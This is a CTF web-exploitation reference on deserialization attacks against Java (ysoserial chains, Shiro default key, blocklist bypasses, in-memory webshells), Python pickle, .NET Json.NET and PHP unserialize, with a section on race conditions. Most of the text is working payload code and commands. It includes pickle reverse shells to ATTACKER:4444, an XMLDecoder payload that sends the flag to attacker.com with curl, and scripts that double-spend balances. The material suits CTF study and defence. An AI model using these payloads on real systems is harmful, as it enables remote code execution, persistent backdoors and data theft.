# CTF Web - Deserialization & Execution Attacks

For core injection attacks (SQLi, SSTI, SSRF, XXE, command injection), see [server-side.md](server-side.md).

## Table of Contents
- [Java Deserialization (ysoserial)](#java-deserialization-ysoserial)
- [Apache Shiro rememberMe Default-Key Deserialization (Shiro-550 / CVE-2016-4437)](#apache-shiro-rememberme-default-key-deserialization-shiro-550--cve-2016-4437-distilled-dis4-shiro-rememberme-2026-08-08)
- [Java Blocklist Bypass via Nested ObjectInputStream](#java-blocklist-bypass-via-nested-objectinputstream-distilled-dis6-web-blade-cc-2026-08-08)
- [Map-Free List Deserialization Triggers via EventListenerList and CodeSigner](#map-free-list-deserialization-triggers-via-eventlistenerlist-and-codesigner-distilled-dis6-web-blade-cc-2026-08-08)
- [Java Deserialization Payload-Generation and JDK Version Pitfalls](#java-deserialization-payload-generation-and-jdk-version-pitfalls-distilled-dis6-web-blade-cc-2026-08-08)
- [Raw Binary Body Past Form-Parsing Frameworks via Multipart Preamble](#raw-binary-body-past-form-parsing-frameworks-via-multipart-preamble-distilled-dis6-web-blade-cc-2026-08-08)
- [In-Process HTTP Echo for Blind Java Deserialization RCE](#in-process-http-echo-for-blind-java-deserialization-rce-distilled-dis6-web-blade-cc-2026-08-08)
- [Python Pickle Deserialization](#python-pickle-deserialization)
- [Race Conditions (Time-of-Check to Time-of-Use)](#race-conditions-time-of-check-to-time-of-use)
- [Pickle Chaining via STOP Opcode Stripping (VolgaCTF 2013)](#pickle-chaining-via-stop-opcode-stripping-volgactf-2013)
- [Java XMLDecoder Deserialization RCE (HackIM 2016)](#java-xmldecoder-deserialization-rce-hackim-2016)
- [.NET JSON TypeNameHandling Deserialization (DefCamp 2017)](#net-json-typenamehandling-deserialization-defcamp-2017)
- [PHP Serialization Length Manipulation via Filter Word Expansion (0CTF 2016)](#php-serialization-length-manipulation-via-filter-word-expansion-0ctf-2016)
- [PHP SoapClient CRLF SSRF via __call() Deserialization (N1CTF 2018)](#php-soapclient-crlf-ssrf-via-__call-deserialization-n1ctf-2018)
- [Java TiedMapEntry + LazyMap + Reflection HashMap Patch (Trend Micro 2018)](#java-tiedmapentry--lazymap--reflection-hashmap-patch-trend-micro-2018)
- [Werkzeug SecureCookie Pickle RCE after SECRET_KEY Leak (CSAW 2018 Finals)](#werkzeug-securecookie-pickle-rce-after-secret_key-leak-csaw-2018-finals)
- [PHP unserialize + Double URL Encoding curl LFI (FireShell CTF 2019)](#php-unserialize--double-url-encoding-curl-lfi-fireshell-ctf-2019)
- [Python Pickle RCE Wrapped in ROT13(Base64) (TAMUctf 2019)](#python-pickle-rce-wrapped-in-rot13base64-tamuctf-2019)
- [PHP unserialize Property Tampering Without Magic Methods (distilled: dis MediaDrive, 2026-08-08)](#php-unserialize-property-tampering-without-magic-methods-distilled-dis-mediadrive-2026-08-08)

---

## Java Deserialization (ysoserial)

**Pattern:** Java apps using `ObjectInputStream.readObject()` on untrusted input. Serialized Java objects in cookies, POST bodies, or ViewState (base64-encoded, starts with `rO0AB` or hex `aced0005`).

**Detection:**
- Base64 decode suspicious blobs — Java serialized data starts with magic bytes `AC ED 00 05`
- Search for `ObjectInputStream`, `readObject`, `readUnshared` in source
- Content-Type `application/x-java-serialized-object`
- Burp extension: Java Deserialization Scanner

**Key insight:** Deserialization triggers code in `readObject()` methods of classes on the classpath. If a "gadget chain" exists (sequence of classes whose `readObject` → method calls lead to arbitrary execution), the attacker gets RCE without needing to upload code.

```bash
# Generate payloads with ysoserial
java -jar ysoserial.jar CommonsCollections1 'id' | base64
java -jar ysoserial.jar CommonsCollections6 'cat /flag.txt' > payload.ser

# Common gadget chains (try in order):
# CommonsCollections1-7 (Apache Commons Collections)
# CommonsBeanutils1 (Apache Commons BeanUtils)
# URLDNS (no execution — DNS callback for blind detection)
# JRMPClient (triggers JRMP connection)
# Spring1/Spring2 (Spring Framework)

# Blind detection via DNS callback (no RCE needed):
java -jar ysoserial.jar URLDNS 'http://attacker.burpcollaborator.net' | base64

# Send payload
curl -X POST http://target/api -H 'Content-Type: application/x-java-serialized-object' \
  --data-binary @payload.ser
```

**Bypass filters:**
- If `ObjectInputStream` subclass blocklists specific classes, try alternative chains
- `ysoserial-modified` and `GadgetProbe` enumerate available gadget classes
- JNDI injection (Java Naming and Directory Interface): `java -jar ysoserial.jar JRMPClient 'attacker:1099'` + `marshalsec` JNDI server
- For Java 17+ (module system restrictions): look for application-specific gadgets or Jackson/Fastjson deserialization instead
- If a `resolveClass()` blocklist kills every stock chain, look for a gadget that makes the app open a *second, plain* `ObjectInputStream` (e.g. `RMIConnector` with a `/stub/<base64>` JMX URL) and hide the banned classes in the inner stream — see [Java Blocklist Bypass via Nested ObjectInputStream](#java-blocklist-bypass-via-nested-objectinputstream-distilled-dis6-web-blade-cc-2026-08-08) (distilled: dis6 web-blade-cc, 2026-08-08)

> 变体 (distilled: dis4 shiro-rememberme, 2026-08-08): When the sink wraps `readObject()` in a framework post-check (e.g. Shiro casting the result to `PrincipalCollection`), a gadget that already executed still produces the failure response — never conclude "gadget failed" from the error signal alone. Probe with readable side effects instead: marker files in the webroot or `URLDNS` callbacks. And `sleep`-based timing is a false negative under `Runtime.exec` (async child, request returns immediately) — use only synchronous, observable side effects for oracle building.

---

## Apache Shiro rememberMe Default-Key Deserialization (Shiro-550 / CVE-2016-4437) (distilled: dis4 shiro-rememberme, 2026-08-08)

**Pattern:** Apache Shiro (≤1.2.4 era) rememberMe cookies are `Base64(random-16-byte-IV || AES-128-CBC-PKCS7(key, IV, serialized-Java-object))`. If the key is the hard-coded historical default `kPH+bIxk5D2deZiIxcaaaA==` (or any key from public Shiro key lists), you can decrypt/forge identities AND feed ysoserial gadgets to the deserializer → RCE.

**Detection signals:**
- Java Servlet/JSP app: `JSESSIONID` cookie, `;jsessionid=` URL rewriting, `.jsp` paths, Tomcat error pages
- Login form with a `rememberMe` checkbox (often pre-checked); "Shiro" in title/comments
- **Confirmation oracle:** send `Cookie: rememberMe=AAAA` → `Set-Cookie: rememberMe=deleteMe` in the response proves server-side Shiro actually parses the cookie. No `deleteMe` on a well-formed cookie = decrypt + deserialize + final type check all succeeded.

**Workflow:**
1. Serialize a *legitimate* `SimplePrincipalCollection("admin")` (tiny helper class compiled against shiro-core), encrypt it under each candidate key. Accepted (no `deleteMe`) = key confirmed. Try the historical default first, then public key lists.
2. Forge identity: the same cookie passes Shiro `user` auth filters. Keep it — you need it for authenticated readback in later steps.
3. Probe gadgets with ysoserial: each candidate chain writes a fixed marker into likely webroots (`/usr/local/tomcat/webapps/ROOT`, `/var/lib/tomcat9/webapps/ROOT`, `/opt/tomcat/webapps/ROOT` — note CATALINA_HOME and webroot can differ), then GET the marker **with the forged cookie**: 200 vs 404 identifies the working chain (CommonsBeanutils1 is a common survivor when CommonsCollections chains all fail).
4. Exfiltrate: same chain writes `id` / `env` / flag candidates into the webroot; read back with the forged identity.

**Why the legal-principal oracle matters:** ysoserial gadget payloads are not `PrincipalCollection`, so they still get `deleteMe` even when the command already ran — `deleteMe` cannot distinguish wrong-key from wrong-gadget. A legal principal survives the full decrypt→deserialize→cast pipeline, giving a clean binary oracle for the AES key before you touch any gadget.

**Pitfalls:**
- `Runtime.exec("sleep N")` spawns an async child and returns immediately — response-time tests are false negatives for both key and gadget. Never judge success by sleep timing; use file markers, DNS/HTTP callbacks, or other sync side effects.
- `Runtime.exec(String)` splits on spaces and ignores pipes/redirects. Base64 the real command, then: `bash -c {echo,B64}|{base64,-d}|{bash,-i}`.
- Static files behind a global auth filter return 302 (not 404) without identity — every readback probe looks negative unless you carry the forged cookie.
- Login form placeholders (`admin`/`password`) are at most hints, not default credentials.
- No local Java: pipe ysoserial.jar into a container via stdin — `docker run --rm -i eclipse-temurin:8-jre sh -c 'cat >/tmp/y.jar; java -jar /tmp/y.jar "$@"' sh GADGET 'CMD' < ysoserial.jar` (Docker Desktop cannot bind-mount WSL `/tmp`; on Windows hosts mount the workspace as `C:/...`).

---

## Java Blocklist Bypass via Nested ObjectInputStream (distilled: dis6 web-blade-cc, 2026-08-08)

**Pattern:** The app guards deserialization with a custom `ObjectInputStream` subclass whose `resolveClass()` rejects class names by `startsWith()` prefix — typically killing `LazyMap`, `TiedMapEntry`, `HashMap`/`Hashtable`, `TemplatesImpl`, `ChainedTransformer`, so every stock ysoserial chain dies before any dangerous method runs.

**Key insight:** the filter lives only in that one stream. Any gadget that makes the *application itself* create a second, plain `ObjectInputStream` skips `resolveClass()` entirely. Instead of finding a substitute for each banned class, smuggle them inside an inner serialized stream.

**Inner-stream sources that need no network (safe for no-egress targets):**
- `RMIConnector.connect()` on a `JMXServiceURL` with `urlPath = /stub/<base64(serial stream)>`: `findRMIServerJRMP()` Base64-decodes the URL path and reads it with a plain `ObjectInputStream` — fully local. Trigger with a single `InvokerTransformer("connect")`; the inner stream may freely use `TemplatesImpl`.
- Commons Collections `PrototypeSerializationFactory.create()` re-serializes its prototype and reads it back with a plain stream; reachable via `LazyList.get(index)` → `Factory.create()`.

**Pitfall — a JRMP callback is not RCE:** `ysoserial JRMPClient` *does* bypass an outer class-name filter (`UnicastRef`/`LiveRef`/`TCPEndpoint` are written as RMI external data, producing no class descriptors for blocklisted RMI internals), so the target really connects to your listener. But the automatic DGC call guards its return value with a strict JEP 290 `ObjectInputFilter` (roughly only `UID`, `VMID`, `Lease`, `Throwable`, `StackTraceElement`, `ArrayList`, immutable-list wrappers, primitives); a stock CC reply is rejected on the spot (`ObjectInputFilter REJECTED: class java.util.HashSet`). Outbound connection ≠ code execution — only pursue JRMP if the chain can issue a *non-DGC* remote call.

---

## Map-Free List Deserialization Triggers via EventListenerList and CodeSigner (distilled: dis6 web-blade-cc, 2026-08-08)

**Pattern:** the usual hash/equals triggers are blocklisted (`HashMap`, `Hashtable`, `TiedMapEntry`, `BadAttributeValueExpException`). Pivot to List/Collection callbacks — Commons Collections decorators fire a factory/transformer on a *single* collection operation, so one `InvokerTransformer` suffices and no `ChainedTransformer` is needed.

**Chain shape (all JDK/CC classes, none typical blocklist entries):**
```text
EventListenerList.readObject
 -> add(InternalError.class, UndoManager)        // type mismatch builds an error message
 -> UndoManager.toString() -> Vector(edits).toString()
 -> CodeSigner.toString() -> signerCertPath.getCertificates().get(0)
 -> X509CertPath.certs := LazyList               // force-set the private field
 -> LazyList.get(0) -> ConstantFactory / TransformedList.set(0, v)
 -> InvokerTransformer.transform(v)              // e.g. "connect", "newTransformer"
```

- `EventListenerList.readObject()` re-registers `(listenerClass, listener)` pairs; a deliberately wrong-type listener makes the thrown exception's message stringify the listener — a `toString()` entry point *during* deserialization.
- `CodeSigner.toString()` calls `getCertificates().get(0)` on its cert path — a List `get()` entry point.
- `LazyList`'s factory can be `ConstantFactory` (yields any serializable object); `TransformedList.set()` invokes its transformer.

**When stuck:** grep the classpath for serializable classes whose `readObject`/`toString`/`equals`/`compareTo` call `get()`/`set()`/`add()`/`iterator()` on an attacker-controlled collection, instead of retrying map/hash triggers.

---

## Java Deserialization Payload-Generation and JDK Version Pitfalls (distilled: dis6 web-blade-cc, 2026-08-08)

- **`writeReplace()` rewrites your payload while you generate it.** E.g. `java.security.cert.CertPath.writeReplace()` swaps a crafted `X509CertPath` for a safe serialization proxy, silently dropping the force-injected `certs` list. General rule: verify the *stream*, not the object — self-deserialize the generated file or dump the class names inside it before blaming the target. If a `writeReplace`/`readResolve` rewrites the graph, neutralize it on the **generator JVM only** (a tiny `-javaagent` that no-ops the method works); the target JVM needs no agent.
- **Match the exact JDK minor version.** Within "Java 8", later updates harden `readObject()`: 8u502's `X509CertPath.readObject()` throws `InvalidObjectException: X509CertPaths are not directly deserializable`, while 8u162 has no such check. A chain failing on your newer test JVM is a *version false negative*, not a broken chain. Read the target JDK from the JAR Manifest (`Build-Jdk`) and test against that exact build.
- **Patched `AnnotationInvocationHandler` kills old CC1-style triggers.** Since 8u71, `AnnotationInvocationHandler.readObject()` copies entries into a new `LinkedHashMap` and never calls `setValue()` on your map — AIH→setValue transformer triggers are dead on any current JDK 8; don't burn time resurrecting them.
- **A 500 can mean success.** If the chain throws *after* your side effect ran (e.g. Xalan `postInitialization()` NPEs after the translet constructor executed), the exploit request returns 500. Judge by the stack trace (are your gadget frames present?) and by exercising the side effect — never by status code alone.

---

## Raw Binary Body Past Form-Parsing Frameworks via Multipart Preamble (distilled: dis6 web-blade-cc, 2026-08-08)

**Pattern:** the endpoint feeds the raw request body to `ObjectInputStream` (e.g. `request.body()` / `getInputStream()`), but the framework pre-parses every non-GET body as `application/x-www-form-urlencoded` before routing (Blade/Netty does). Binary serialization bytes contain `%` sequences, so the form parser errors out *before* the controller ever runs.

**Bypass — parser discrepancy with a multipart preamble:**
```http
POST /TARGET_ENDPOINT HTTP/1.1
Host: TARGET
Content-Type: multipart/form-data; boundary=BOUNDARY
Content-Length: <len>

<raw binary stream>\r\n--BOUNDARY--\r\n
```

- Omit the opening boundary: multipart parsers treat everything before the first `--BOUNDARY` as *preamble* and ignore it, so no form/URL decoding touches your bytes.
- The controller still gets the full raw body via `request.body()`; `readObject()` returns after the first complete object, so the trailing CRLF and closing boundary are harmless.
- Validate the wrapper locally first with a trivial stream (one serialized String) before debugging gadget chains through it.

**Ops pitfall:** when testing loopback or freshly spawned instances, an environment HTTP proxy fabricates misleading results (`502` via proxy vs `connection refused` direct). Use `curl --noproxy '*'` so you know which layer is actually answering.

---

## In-Process HTTP Echo for Blind Java Deserialization RCE (distilled: dis6 web-blade-cc, 2026-08-08)

**Pattern:** deserialization gives RCE, but the target has no egress and command output never reaches the response. DNS/timing exfil is flaky — instead have the executed code plant an echo point *inside the running web process*.

**How:** the class your gadget instantiates (e.g. a `TemplatesImpl` translet, whose constructor/static initializer runs during `newTransformer()`) grabs the framework's routing context and registers a catch-all handler that runs a command from a request header and writes stdout/stderr into the response:
- Blade: from `WebContext` reach `HttpServerHandler.routeMatcher`, register `ALL /ECHO_PATH`.
- Servlet stacks: add a `Filter`/`Servlet` through `ServletContext` (the classic "memory webshell"); Spring: register a mapping on the `RequestMappingHandlerMapping`.

```bash
curl --noproxy '*' http://TARGET/ECHO_PATH -H 'cmd: cat /flag'
```

Verify a candidate flag with a second, independent request that does an exact string compare *inside the target shell* before recording it.

**Key insight:** turning one-shot RCE into a persistent in-process route gives an interactive HTTP shell that satisfies the common CTF "no egress" constraint, and later file reads / flag verification / debugging are far more reliable than OOB channels.

---

## Python Pickle Deserialization

**Pattern:** Python apps deserializing untrusted data with `pickle.loads()`, `pickle.load()`, or `shelve`. Common in Flask/Django session cookies, cached objects, ML model files (`.pkl`), Redis-stored objects.

**Detection:**
- Base64 blobs containing `\x80\x04\x95` (pickle protocol 4) or `\x80\x05\x95` (protocol 5)
- Source code: `pickle.loads()`, `pickle.load()`, `_pickle`, `shelve.open()`, `joblib.load()`, `torch.load()`
- Flask sessions with `pickle` serializer (vs default `json`)

**Key insight:** Python's `pickle.loads()` calls `__reduce__()` on deserialized objects, which can return `(os.system, ('command',))` — instant RCE. There is NO safe way to deserialize untrusted pickle data.

```python
import pickle, base64, os

class RCE:
    def __reduce__(self):
        return (os.system, ('cat /flag.txt',))

payload = base64.b64encode(pickle.dumps(RCE())).decode()
print(payload)

# For reverse shell:
class RevShell:
    def __reduce__(self):
        return (os.system, ('bash -c "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"',))

# Using exec for multi-line payloads:
class ExecRCE:
    def __reduce__(self):
        return (exec, ('import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])',))
```

**Bypass restricted unpicklers:**
- `RestrictedUnpickler` may allowlist specific modules — chain through allowed classes
- If `builtins` allowed: `(__builtins__.__import__, ('os',))` then chain `.system()`
- YAML deserialization (`yaml.load()` without `Loader=SafeLoader`) has similar RCE via `!!python/object/apply:os.system`
- NumPy `.npy`/`.npz` files: `numpy.load(allow_pickle=True)` triggers pickle

---

## Race Conditions (Time-of-Check to Time-of-Use)

**Pattern:** Server checks a condition (balance, registration uniqueness, coupon validity) then performs an action in separate steps. Concurrent requests between check and action bypass the validation.

**Key insight:** Send identical requests simultaneously. The server reads the "before" state for all of them, then applies all changes — each request sees the pre-modification state.

```python
import asyncio, aiohttp

async def race(url, data, headers, n=20):
    """Send n identical requests simultaneously"""
    async with aiohttp.ClientSession() as session:
        tasks = [session.post(url, json=data, headers=headers) for _ in range(n)]
        responses = await asyncio.gather(*tasks)
        for r in responses:
            print(r.status, await r.text())

asyncio.run(race('http://target/api/transfer',
    {'to': 'attacker', 'amount': 1000},
    {'Cookie': 'session=...'},
    n=50))
```

**Common CTF race condition targets:**
- **Double-spend / balance bypass:** Transfer or purchase endpoint checked `if balance >= amount` → send 50 simultaneous transfers, all see original balance
- **Coupon/code reuse:** Single-use codes validated then marked used → redeem simultaneously before mark
- **Registration uniqueness:** `if not user_exists(name)` → register same username concurrently, one overwrites the other (admin account takeover)
- **File upload + use:** Upload file, server validates then moves → access file between upload and validation (or between validation and deletion)

```bash
# Turbo Intruder (Burp) — most reliable for precise timing
# Or use curl with GNU parallel:
seq 50 | parallel -j50 curl -s -X POST http://target/api/redeem \
  -H 'Cookie: session=TOKEN' -d 'code=SINGLE_USE_CODE'
```

**Detection in source code:**
- Non-atomic read-then-write patterns without locks/transactions
- `SELECT ... UPDATE` without `FOR UPDATE` or serializable isolation
- File operations: `if os.path.exists()` then `open()` (classic TOCTOU)
- Redis `GET` then `SET` without `WATCH`/`MULTI`

---

## Pickle Chaining via STOP Opcode Stripping (VolgaCTF 2013)

**Pattern:** Chain multiple pickle operations in a single `pickle.loads()` call by stripping the STOP opcode (`\x2e`) from the first payload and concatenating a second payload.

**Key insight:** The pickle VM executes instructions sequentially. Removing the STOP opcode from the first serialized object causes the deserializer to continue executing the second payload's `__reduce__` call. Combined with `os.dup2()` to redirect stdout to the socket FD, this enables output capture from `os.system()` over the network.

```python
import pickle, os

class Redirect:
    def __reduce__(self):
        return (os.dup2, (5, 1))  # Redirect stdout to socket fd 5

class Execute:
    def __reduce__(self):
        return (os.system, ('cat /flag.txt',))

# Strip STOP opcode from first payload, concatenate second
payload = pickle.dumps(Redirect())[:-1] + pickle.dumps(Execute())
```

**When to use:** Remote pickle deserialization where command output is not returned. Chain `dup2` first to redirect stdout/stderr to the socket, then execute commands.

---

## Java XMLDecoder Deserialization RCE (HackIM 2016)

Java's `XMLDecoder` automatically instantiates classes and invokes methods from XML input. Craft XML to execute arbitrary commands:

```xml
<object class="java.lang.Runtime" method="getRuntime">
  <void method="exec">
    <array class="java.lang.String" length="3">
      <void index="0"><string>/bin/sh</string></void>
      <void index="1"><string>-c</string></void>
      <void index="2"><string>curl attacker.com/?c=$(cat /flag)</string></void>
    </array>
  </void>
</object>
```

**Key insight:** Unlike binary Java deserialization, XMLDecoder provides a text-based gadget-free path to RCE — no gadget chain needed.

---

## .NET JSON TypeNameHandling Deserialization (DefCamp 2017)

**Pattern:** Json.NET (Newtonsoft.Json) with `TypeNameHandling.All` or `TypeNameHandling.Objects` deserializes the `$type` field to instantiate arbitrary classes. By injecting a `$type` value pointing to a privileged class in the loaded assemblies, an attacker can execute arbitrary code or access protected functionality.

```csharp
// Vulnerable server-side code:
var settings = new JsonSerializerSettings {
    TypeNameHandling = TypeNameHandling.All  // UNSAFE: deserializes $type field
};
var obj = JsonConvert.DeserializeObject(userInput, settings);
```

```json
// Basic injection — instantiate a class with a dangerous constructor/property:
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System",
    "StartInfo": {
      "$type": "System.Diagnostics.ProcessStartInfo, System",
      "FileName": "cmd.exe",
      "Arguments": "/c calc.exe"
    }
  }
}
```

```json
// Simpler: inject a custom application class to escalate privileges:
{
  "$type": "MyApp.Models.AdminCommand, MyApp",
  "Action": "ReadFlag",
  "TargetPath": "/flag.txt"
}
```

```python
import requests, json

# Target: endpoint deserializing JSON with TypeNameHandling.All
payload = {
    "$type": "MyApp.Commands.ExecuteCommand, MyApp",
    "Command": "cat /flag"
}

r = requests.post("http://target/api/process",
                  json=payload,
                  headers={"Content-Type": "application/json"})
print(r.text)
```

**Gadget chains for RCE (ysoserial.net):**
```bash
# Generate Json.NET payload with ysoserial.net:
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "calc.exe"
# Common gadgets: ObjectDataProvider, WindowsIdentity, ActivitySurrogateSelector
```

**Detection:** .NET/ASP.NET application, JSON requests. Look for `$type` in API responses (if the server also serializes with TypeNameHandling). Check error messages for Newtonsoft.Json stack traces.

**Key insight:** `$type` in Json.NET can instantiate any class in the loaded assemblies. Any class with dangerous constructors, implicit conversions, or settable properties that trigger side effects becomes an attack surface. Use `ysoserial.net` to enumerate known gadget chains. Defense: use `TypeNameHandling.None` (default) and a custom `ISerializationBinder` allowlist.

---

## PHP Serialization Length Manipulation via Filter Word Expansion (0CTF 2016)

**Pattern:** A post-serialization string filter replaces "where" (5 chars) with "hacker" (6 chars), creating a length mismatch in the serialized string. The serialized length field says N bytes, but after expansion the actual string is longer, causing the PHP deserializer to read past the intended boundary and parse attacker-controlled data as serialized fields.

```php
// The target payload to inject as a serialized field:
$payload = '";}s:5:"photo";s:10:"config.php";}';
// Repeat "where" enough times so the expansion (5->6 per word) overflows
// by exactly strlen($payload) bytes:
$_POST['nickname[]'] = str_repeat("where", strlen($payload)) . $payload;
```

**How it works:**
1. Application serializes user input into `s:170:"wherewhere...PAYLOAD";`
2. Filter replaces each "where" (5) with "hacker" (6), adding 1 byte per occurrence
3. After replacement, actual string is longer than the serialized length field
4. PHP deserializer reads exactly `s:170:` bytes, stops mid-string, and finds the injected `";}s:5:"photo";s:10:"config.php";}` as the next serialized field

**Key insight:** Any post-serialization string expansion or contraction creates exploitable length mismatches for object injection. Look for word filters, censorship, or sanitization applied after `serialize()` but before storage/`unserialize()`.

---

### PHP SoapClient CRLF SSRF via __call() Deserialization (N1CTF 2018)

**Pattern:** When PHP deserializes a `SoapClient` object and a non-existent method is called on it, the `__call()` magic method fires an HTTP request. CRLF injection in the `uri` parameter allows crafting arbitrary HTTP requests to localhost (SSRF). This turns any deserialization sink + method call into a full SSRF primitive.

**How it works:**
1. Attacker crafts a serialized `SoapClient` with CRLF-injected `uri` parameter
2. Application deserializes the object (via `unserialize()`, session handler, or other deserialization sink)
3. When any undefined method is called on the deserialized object, `__call()` triggers
4. `SoapClient` sends an HTTP request to `location` with the crafted `uri` containing injected headers and body

```php
$p = array(
    'uri' => "http://127.0.0.1/\r\nContent-Length:0\r\n\r\nPOST /index.php?action=login HTTP/1.1\r\nHost: 127.0.0.1\r\nCookie: PHPSESSID=XXX\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 42\r\n\r\nusername=admin&password=nu1ladmin&code=XXX\r\n\r\nPOST /foo\r\n",
    'location' => 'http://127.0.0.1/'
);
$soap = new SoapClient(null, $p);
// When getcountry() called on deserialized object -> triggers __call() -> sends crafted HTTP
```

```python
import requests

# Generate the serialized SoapClient payload
# The CRLF in uri smuggles a complete second HTTP request
php_serialize_script = '''
<?php
$target = "http://127.0.0.1/";
$post_body = "username=admin&password=nu1ladmin&code=XXX";
$headers = array(
    'X-Forwarded-For: 127.0.0.1',
    'Cookie: PHPSESSID=target_session_id'
);
$payload = array(
    'uri' => "http://127.0.0.1/\\r\\nContent-Length:0\\r\\n\\r\\nPOST /index.php?action=login HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\n" . implode("\\r\\n", $headers) . "\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: " . strlen($post_body) . "\\r\\n\\r\\n" . $post_body . "\\r\\n\\r\\nPOST /foo\\r\\n",
    'location' => $target
);
echo serialize(new SoapClient(null, $payload));
?>
'''

# The serialized payload is then injected into the deserialization sink
# e.g., via session manipulation, cookie injection, or POST parameter
```

**Common trigger chains:**
```text
unserialize(user_input) → $obj->anyMethod() → SoapClient::__call() → HTTP request
session_start() with custom handler → SoapClient in session → __call() on access
```

**Key insight:** PHP's SoapClient `__call()` magic method fires HTTP requests when any undefined method is called. CRLF injection in the URI parameter smuggles complete HTTP requests, enabling authenticated SSRF to localhost. This is especially powerful when combined with other PHP deserialization vectors (session handlers, `phar://` wrappers) since `SoapClient` is a built-in PHP class requiring no additional libraries. Look for any code path where a deserialized object has a method called on it.

---

## Java TiedMapEntry + LazyMap + Reflection HashMap Patch (Trend Micro 2018)

**Pattern:** Custom Java gadget chain that calls a static method (`Flag.getFlag()`) without any off-the-shelf ysoserial gadget. The chain uses `TiedMapEntry` wrapping a `LazyMap` whose factory is a `ChainedTransformer(ConstantTransformer(Flag.class), InvokerTransformer("getMethod", ...), InvokerTransformer("invoke", ...))`. Because LazyMap evaluates its factory on `get()` before serialization completes, the payload must smuggle the TiedMapEntry into a parent HashMap *after* building it — done by reflecting into `HashMap.table` and writing the entry directly.

```java
// Build the transformer chain (classic Commons Collections)
Transformer[] chain = new Transformer[] {
    new ConstantTransformer(Flag.class),
    new InvokerTransformer("getMethod",
        new Class[]{String.class, Class[].class},
        new Object[]{"getFlag", new Class[0]}),
    new InvokerTransformer("invoke",
        new Class[]{Object.class, Object[].class},
        new Object[]{null, new Object[0]}),
};
Map inner = LazyMap.decorate(new HashMap(), new ChainedTransformer(chain));
TiedMapEntry entry = new TiedMapEntry(inner, "trigger");

// Wrap in HashMap WITHOUT triggering LazyMap resolution:
HashMap<Object, Object> outer = new HashMap<>();
outer.put("placeholder", "x");            // force allocation of table[]
Map.Entry[] table = (Map.Entry[]) Whitebox.getInternalState(outer, "table");
table[0] = new HashMap.Node(0, "payload", entry, null);
Whitebox.setInternalState(outer, "table", table);

// Serialize and send
ByteArrayOutputStream out = new ByteArrayOutputStream();
new ObjectOutputStream(out).writeObject(outer);
byte[] payload = out.toByteArray();
```

**Key insight:** The Commons Collections `LazyMap` + `ChainedTransformer` primitive can call any static method, not just `Runtime.exec`. When a CTF challenge adds its own `Flag.getFlag()` helper expecting the JVM to enforce access control, the same gadget chain used for RCE gives you direct method invocation. The tricky part is that calling `outer.put(payload, "x")` while building the HashMap would immediately resolve the LazyMap and leak the flag to the builder process — use reflection (`Whitebox.setInternalState` from PowerMock, or raw `Field.setAccessible(true)`) to write the TiedMapEntry into `HashMap.table` after the map is otherwise populated.

**References:** Trend Micro CTF 2018 — Raimund Genes Cup Misc 300, writeup 11293

---

## Werkzeug SecureCookie Pickle RCE after SECRET_KEY Leak (CSAW 2018 Finals)

**Pattern:** `werkzeug.contrib.securecookie.SecureCookie` serializes session data with `pickle`. Once the Flask `SECRET_KEY` leaks (for example via SSRF reading `/proc/self/environ`), any cookie re-signs cleanly, so a `__reduce__` gadget fires on deserialization.

```python
import pickle, subprocess
from werkzeug.contrib.securecookie import SecureCookie

class Pwn:
    def __reduce__(self):
        return (subprocess.check_output, (['cat', '/flag.txt'],))

cookie = SecureCookie({'name': Pwn()}, SECRET_KEY).serialize()
# Set Cookie: session=<cookie> and read the flag from the response
```

**Key insight:** Any framework that mixes `pickle` with HMAC-signed cookies is a SECRET_KEY leak away from RCE. Flask's default `itsdangerous` uses JSON, but older apps on `SecureCookie` or custom signers still ship pickle.

**References:** CSAW 2018 Finals — NekoCat, writeups 12130, 12144

---

## PHP unserialize + Double URL Encoding curl LFI (FireShell CTF 2019)

**Pattern:** A PHP endpoint unserializes `$_GET['gg']`, and the gadget's `__destruct()` calls `doit()` which `curl`s `$this->url`. A blacklist blocks `.php`/`.txt`/`.html` via `strpos($this->url, $ext)`, but PHP decodes the query string once before `unserialize` — anything double URL-encoded (e.g. `%252e` for `.`) survives that decode as literal `%2e`, misses the `strpos` check, then gets decoded a second time by curl before the file is read.

```php
class SHITS {
    private $url    = "file:///var/www/html/config.php";
    private $method = "doit";
    private $addr; private $host; private $name;
}
// Replace '.' with '%252e' AFTER serialize(), then fix the string length.
// "file:///var/www/html/config.php" (31) -> "file:///var/www/html/config%252ephp" (35 bytes on the wire,
// 33 chars after the first decode), so set s:33 in the serialized blob.
print str_replace('.', '%252e', urlencode(serialize(new SHITS)));
```
```http
GET /?gg=O%3A5%3A%22SHITS%22%3A5%3A%7B...s%3A33%3A%22file%3A%2F%2F%2Fvar%2Fwww%2Fhtml%2Fconfig%252ephp%22...%7D
```

**Key insight:** When a filter uses `strpos`/`preg_match` *before* URL decoding but the downstream consumer decodes again, double-encoded payloads bypass text-based blacklists. With PHP `unserialize`, remember the `s:<len>` prefix must match the byte count *after* PHP's first URL decode (33 here, not 31 or 35) or the object fails to deserialize silently.

**References:** FireShell CTF 2019 — Vice, writeup 13221

---

## Python Pickle RCE Wrapped in ROT13(Base64) (TAMUctf 2019)

**Pattern:** Backup/restore endpoint round-trips Python objects through `pickle`, but encodes the result as `rot13(base64(pickle.dumps(obj)))` to obscure the format. The wrapper does not change exploitability — compose the inverse transforms before sending a `__reduce__` payload:

```python
import base64, codecs, pickle, subprocess

def make_backup(obj):
    s = base64.b64encode(pickle.dumps(obj)).decode()
    return codecs.encode(s, 'rot-13')

def parse_backup(blob):
    s = codecs.decode(blob, 'rot-13')
    return pickle.loads(base64.b64decode(s))

class RunBinSh:
    def __reduce__(self):
        return (subprocess.Popen, (('/bin/sh',),))

print(make_backup(RunBinSh()))
# -> tNAwp3IvpUWiL2Im... paste into the "Load your backed up list" prompt
```
Send the output into the app's load endpoint; pickle instantiates `subprocess.Popen(('/bin/sh',))` on deserialize and you land in a shell.

